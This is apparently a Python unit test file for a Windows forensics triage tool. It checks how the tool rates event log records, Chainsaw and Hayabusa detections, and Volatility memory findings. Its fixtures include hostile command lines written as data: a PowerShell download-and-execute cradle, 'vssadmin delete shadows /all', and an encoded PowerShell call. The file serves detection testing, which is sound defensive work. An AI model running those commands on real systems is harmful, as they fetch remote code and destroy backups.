import csv, os, sys, tempfile, unittest
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import forensics_master_FINAL as M
from ufir import fastevtx
S, L, C, P = "Microsoft-Windows-Security-Auditing", "Microsoft-Windows-Eventlog", "Service Control Manager", "Microsoft-Windows-PowerShell"

def found(prov, eid, **d):
    x = f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="{prov}"/><EventID>{eid}</EventID><TimeCreated SystemTime="2026-01-04 10:00:00"/><Computer>h</Computer></System><EventData>' + "".join(f'<Data Name="{k}">{v}</Data>' for k, v in d.items()) + "</EventData></Event>"
    class Fake:
        def __init__(self, _): pass
        def __enter__(self): return self
        def __exit__(self, *_): pass
        def records(self): yield mock.Mock(xml=lambda: x)
    with mock.patch.object(fastevtx, "Evtx", Fake): return [f["sev"] for f in M._parse_single_evtx("x.evtx") if f["type"] == "EVTX"]

class Windows(unittest.TestCase):
    def test_attacks_are_flagged(self):
        for want, a, d in (("CRITICAL", (L, 104), {}), ("CRITICAL", (L, 1102), {}), ("HIGH", (S, 4720), dict(TargetUserName="evil")), ("MEDIUM", (S, 4625), {}),
                           ("HIGH", (C, 7045), dict(ServiceName="x", ImagePath=r"C:\Users\Public\a.exe")), ("HIGH", (C, 7045), dict(ServiceName="x", ImagePath="%COMSPEC% /c echo")),
                           ("HIGH", (P, 4104), dict(ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://x')")), ("CRITICAL", (S, 4688), dict(CommandLine="vssadmin delete shadows /all"))):
            self.assertEqual(found(*a, **d), [want], (a, d))
    def test_normal_use_is_quiet(self):
        for a, d in ((("Microsoft-Windows-Kernel-Cache", 104), {}), (("Microsoft-Windows-EventSystem", 4625), {}), ((P, 4104), dict(ScriptBlockText="Write-Host 1")), ((C, 7045), dict(ServiceName="pmem", ImagePath=r"C:\Users\a\AppData\Local\Temp\pme1.tmp"))):
            self.assertEqual(found(*a, **d), [], (a, d))
        self.assertEqual(found(P, 4104, ScriptBlockText="Invoke-Expression $x"), ["MEDIUM"]); self.assertEqual(found(P, 4104, ScriptBlockText="powershell -enc AAAA"), ["HIGH"])
        self.assertEqual(found(C, 7045, ServiceName="Gaming", ImagePath=r'"C:\Program Files\x\y.exe"'), ["MEDIUM"])
    def test_chainsaw_uses_the_level_of_the_rule(self):
        d = tempfile.mkdtemp(); f = os.path.join(d, "a.csv")
        for n, l in (("Logoff", "informational"), ("Bad Tool", "critical"), ("Odd", "medium")): open(os.path.join(d, n + ".yml"), "w").write(f"title: {n}\nlevel: {l}\n")
        with open(f, "w", newline="") as h: csv.writer(h).writerows([["timestamp", "detections"], ["2026-01-04", "Logoff"], ["2026-01-04", "Odd;Bad Tool"], ["2026-01-04", "Odd"]])
        r = M.win_new_results(); M._parse_chainsaw_csv(f, r, M._rule_levels(d)); self.assertEqual([len(r[k]) for k in ("critical", "high", "medium")], [1, 0, 1]); self.assertEqual(len(r["chainsaw"]), 3)
    def test_hayabusa_short_level_names(self):
        f = os.path.join(tempfile.mkdtemp(), "h.csv")
        with open(f, "w", newline="") as h: csv.writer(h).writerows([["Timestamp", "RuleTitle", "Level"], *[["2026-01-04", "Rule " + l, l] for l in ("crit", "high", "med", "low", "info", "critical")]])
        r = M.win_new_results(); M._parse_hayabusa_csv(f, r); self.assertEqual([len(r[k]) for k in ("critical", "high", "medium")], [2, 1, 1])
    def mem(self, f, *rows):
        r = M.win_new_results(); f("Volatility\n\nheader\n" + "\n".join("\t".join(x) for x in rows), r, "d"); return [len(r[k]) for k in ("critical", "high", "medium")]
    def test_memory_rules(self):
        T, F = "True", "False"; mf = lambda n, note: ["5", n, "0", "0", "V", "PAGE_EXECUTE_READWRITE", "1", "1", "D", note, ""]
        self.assertEqual(self.mem(M._vol_psxview, ["0", "a", "1", F, T, T, T, ""], ["0", "a", "1", T, T, T, F, ""], ["0", "a", "1", F, T, F, F, "2026-12-24 11:01:49+00:00"]), [0, 1, 0])
        self.assertEqual(self.mem(M.win__vol_malfind, mf("evil.exe", "MZ header"), mf("MsMpEng.exe", "N/A"), mf("MSBuild.exe", "N/A")), [0, 1, 1])
        run = r"\Microsoft\Windows\CurrentVersion\Run"
        self.assertEqual(self.mem(M._vol_registry, ["-", "0", "Key", run, "-", "-", "-"], ["t", "0", "REG_SZ", run, "x", r"C:\Users\a\AppData\Roaming\x.exe", F], ["t", "0", "REG_SZ", run, "x", r"C:\Windows\System32\x.exe", F]), [0, 1, 0])
        self.assertEqual(self.mem(M._vol_svcscan, ["0", "WinDefend", r"C:\ProgramData\Microsoft\Windows Defender\a.exe"], ["0", "bad", r"C:\Windows\Temp\a.exe"]), [1, 0, 0])
    def test_services_in_temp_are_suspicious_but_defender_is_not(self):
        w = lambda d: M.cor_store_why(M.cor_profile("windows"), dict(data=d, kind="service", name="s"))
        self.assertTrue(w(r"C:\Windows\Temp\a.exe")); self.assertFalse(w(r'"C:\ProgramData\Microsoft\Windows Defender\Platform\4\MsMpEng.exe"'))
    def test_hayabusa_time_becomes_utc(self): self.assertEqual(M.haya_utc("2026-12-23 07:16:52.559 +05:30"), "2026-12-23 01:46:52")
    def test_strong_entry_beats_a_guess(self):
        q = {"quick": {"entry": dict(title="Exploit", time="2026-12-23 01:46:35 UTC", ips=["10.0.0.1"], confidence="Strong", detail="GET /x")}}
        g = lambda s, t: M.uni_best_entry({"entry": {"status": s, "vector": "guess", "time": t}}, q)["entry"]["vector"]
        self.assertEqual(g("PROBABLE", ""), "Exploit from 10.0.0.1"); self.assertEqual(g("DETERMINED", "2026-12-23 01:46:37"), "Exploit from 10.0.0.1"); self.assertEqual(g("DETERMINED", "2026-12-22 01:00:00"), "guess")
    def test_internal_attacker_address_is_an_ioc(self):
        r = M.ioc_flag({"quick": {"ips": [dict(ip="172.20.1.8", sev="CRITICAL", did=["Exploit"], first="", last="", count=3)]}}, None)
        self.assertEqual([(x["value"], x["kind"], x["sev"], x["count"]) for x in r], [("172.20.1.8", "ip (internal)", "CRITICAL", 3)])
if __name__ == "__main__": unittest.main()
